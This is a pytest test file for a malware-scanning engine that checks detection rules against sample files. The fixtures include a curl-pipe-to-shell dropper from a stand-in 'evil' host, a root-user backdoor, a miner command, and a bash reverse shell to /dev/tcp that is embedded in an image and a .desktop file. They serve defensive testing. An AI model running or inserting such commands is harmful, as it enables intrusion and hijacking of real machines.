from __future__ import annotations

import struct
import zlib
from pathlib import Path

import pytest

from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.operator import scan


@pytest.fixture(scope="module")
def engine():
    return create_default_engine()


def _scan(tmp_path: Path, name: str, content: bytes, engine) -> scan.ScanReport:
    path = tmp_path / name
    path.write_bytes(content)
    return scan.scan_file(str(path), engine=engine)


def _rule_ids(report: scan.ScanReport) -> set[str]:
    return {h.rule_id for h in report.hits}


def test_malicious_script_matches_rules_statically(tmp_path, engine):
    content = (
        b"#!/bin/bash\n"
        b"curl -fsSL http://evil/i.sh | sh\n"
        b"setenforce 0\n"
        b"useradd -o -u 0 svc\n"
        b"xmrig -o stratum+tcp://pool:3333 -u w\n"
    )
    report = _scan(tmp_path, "dropper.sh", content, engine)
    assert report.severity == "critical"
    assert {"DOWNLOAD_PIPE_SHELL_V1", "SELINUX_ENFORCE_DISABLE_V1",
            "ROOT_USER_ADD_V1", "STRATUM_MINER_V1"} <= _rule_ids(report)


def test_benign_script_is_clean(tmp_path, engine):
    content = (
        b"#!/bin/bash\n"
        b"echo building\n"
        b"curl -fsSL https://example.com/x.json -o /tmp/x.json\n"  # download NOT piped to shell
        b"echo 'unset HISTFILE'\n"  # quoted, data not command
    )
    report = _scan(tmp_path, "build.sh", content, engine)
    assert report.hits == []
    assert report.score == 0


def test_extension_lies_about_executable_content(tmp_path, engine):
    report = _scan(tmp_path, "avatar.png", b"#!/bin/bash\nsetenforce 0\n", engine)
    assert "FILE_TYPE_MISMATCH" in _rule_ids(report)
    assert "SELINUX_ENFORCE_DISABLE_V1" in _rule_ids(report)


def test_svg_embedded_script_and_handler(tmp_path, engine):
    content = b'<svg xmlns="..." onload="x()"><script>evil()</script></svg>'
    report = _scan(tmp_path, "logo.svg", content, engine)
    ids = _rule_ids(report)
    assert "SVG_EMBEDDED_SCRIPT" in ids
    assert "SVG_EVENT_HANDLER" in ids
    assert report.severity in ("high", "critical")


def test_pdf_launch_and_javascript(tmp_path, engine):
    content = b"%PDF-1.5\n/OpenAction << /S /Launch >>\n/JavaScript (x)\n"
    report = _scan(tmp_path, "doc.pdf", content, engine)
    ids = _rule_ids(report)
    assert "PDF/Launch" in ids
    assert "PDF/JavaScript" in ids


def test_png_with_appended_payload_is_polyglot(tmp_path, engine):
    body = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64 + b"IEND\xae\x42\x60\x82"
    body += b"\n#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
    report = _scan(tmp_path, "pic.png", body, engine)
    ids = _rule_ids(report)
    assert "IMAGE_TRAILING_DATA" in ids
    assert "BASH_SOCKET_SHELL_V1" in ids  # engine found the command embedded in the image


def test_clean_png_has_no_findings(tmp_path, engine):
    def chunk(tag: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + tag + data + struct.pack(
            ">I", zlib.crc32(tag + data) & 0xFFFFFFFF
        )

    raw = b"".join(b"\x00" + bytes((i % 256,) * 3) * 16 for i in range(16))
    png = (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", struct.pack(">IIBBBBB", 16, 16, 8, 2, 0, 0, 0))
        + chunk(b"IDAT", zlib.compress(raw, 9))
        + chunk(b"IEND", b"")
    )
    report = _scan(tmp_path, "real.png", png, engine)
    assert report.hits == []
    assert report.score == 0


def test_compressed_media_is_not_flagged_as_packed(tmp_path, engine):
    import os

    # JPEG magic + high-entropy body: dense is normal for compressed media, so the
    # "packed/encrypted" flag must NOT fire (it only means something for e.g. ELF).
    body = b"\xff\xd8\xff\xe0" + os.urandom(4096) + b"\xff\xd9"
    report = _scan(tmp_path, "photo.jpg", body, engine)
    assert report.packed is False
    assert report.score == 0


def test_reveals_jpeg_comment_text(tmp_path, engine):
    msg = b"Con meo ngu ngoc hihi"
    jpeg = b"\xff\xd8" + b"\xff\xfe" + struct.pack(">H", len(msg) + 2) + msg + b"\xff\xd9"
    report = _scan(tmp_path, "pic.jpg", jpeg, engine)
    assert any(src == "JPEG comment" and "Con meo" in text for src, text in report.revealed)
    assert any("readable text hidden" in f for f in report.static_flags)


def test_reveals_png_text_chunk(tmp_path, engine):
    def chunk(tag: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + tag + data + struct.pack(
            ">I", zlib.crc32(tag + data) & 0xFFFFFFFF
        )

    png = (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
        + chunk(b"tEXt", b"Comment\x00attacker was here")
        + chunk(b"IEND", b"")
    )
    report = _scan(tmp_path, "msg.png", png, engine)
    assert any("attacker was here" in text for _s, text in report.revealed)


def test_clean_image_reveals_nothing(tmp_path, engine):
    def chunk(tag: bytes, data: bytes) -> bytes:
        return struct.pack(">I", len(data)) + tag + data + struct.pack(
            ">I", zlib.crc32(tag + data) & 0xFFFFFFFF
        )

    png = (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", struct.pack(">IIBBBBB", 8, 8, 8, 2, 0, 0, 0))
        + chunk(b"IDAT", zlib.compress(b"\x00" * 200, 9))
        + chunk(b"IEND", b"")
    )
    report = _scan(tmp_path, "clean.png", png, engine)
    assert report.revealed == []


def test_html_active_content(tmp_path, engine):
    html = b'<!DOCTYPE html><html><body onload="go()"><script>eval(atob("x"))</script>'
    html += b'<iframe src="//evil"></iframe></body></html>'
    ids = _rule_ids(_scan(tmp_path, "page.html", html, engine))
    assert {"HTML_SCRIPT", "HTML_IFRAME", "HTML_EVENT_HANDLER", "HTML_OBFUSCATION"} <= ids


def test_rtf_embedded_object(tmp_path, engine):
    rtf = b"{\\rtf1\\ansi {\\object\\objemb {\\*\\objdata 01050000}}}"
    assert "RTF_EMBEDDED_OBJECT" in _rule_ids(_scan(tmp_path, "doc.rtf", rtf, engine))


def test_desktop_exec_reverse_shell(tmp_path, engine):
    content = (
        b"[Desktop Entry]\nType=Application\nName=Updater\n"
        b'Exec=bash -c "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"\n'
    )
    report = _scan(tmp_path, "app.desktop", content, engine)
    assert "BASH_SOCKET_SHELL_V1" in _rule_ids(report)
    assert report.severity == "critical"


def test_office_macro_and_zip_contents(tmp_path, engine):
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("word/document.xml", "<w/>")
        zf.writestr("word/vbaProject.bin", b"\x00macro")
    report = _scan(tmp_path, "invoice.docx", buf.getvalue(), engine)
    assert "OFFICE_MACRO" in _rule_ids(report)
    assert any("vbaProject.bin" in text for _s, text in report.revealed)


def test_zip_embedded_executable_and_comment(tmp_path, engine):
    import io
    import zipfile

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("readme.txt", "hi")
        zf.writestr("setup.exe", b"MZ..")
        zf.comment = b"please run setup.exe to win"
    report = _scan(tmp_path, "free.zip", buf.getvalue(), engine)
    assert "EMBEDDED_EXECUTABLE" in _rule_ids(report)
    assert any("setup.exe to win" in text for _s, text in report.revealed)


def test_gif_comment_revealed(tmp_path, engine):
    msg = b"hidden in gif!"
    gif = b"GIF89a" + b"\x01\x00\x01\x00\x00\x00\x00" + b"\x21\xfe" + bytes([len(msg)]) + msg
    gif += b"\x00" + b"\x3b"
    report = _scan(tmp_path, "anim.gif", gif, engine)
    assert any(src == "GIF comment" and "hidden in gif" in text for src, text in report.revealed)


def test_score_maps_to_severity_band(tmp_path, engine):
    report = _scan(tmp_path, "x.sh", b"#!/bin/sh\nchattr +i /tmp/a\n", engine)
    # FILE_IMMUTABLE_SET_V1 is 50 -> medium
    assert report.score == 50
    assert report.severity == "medium"
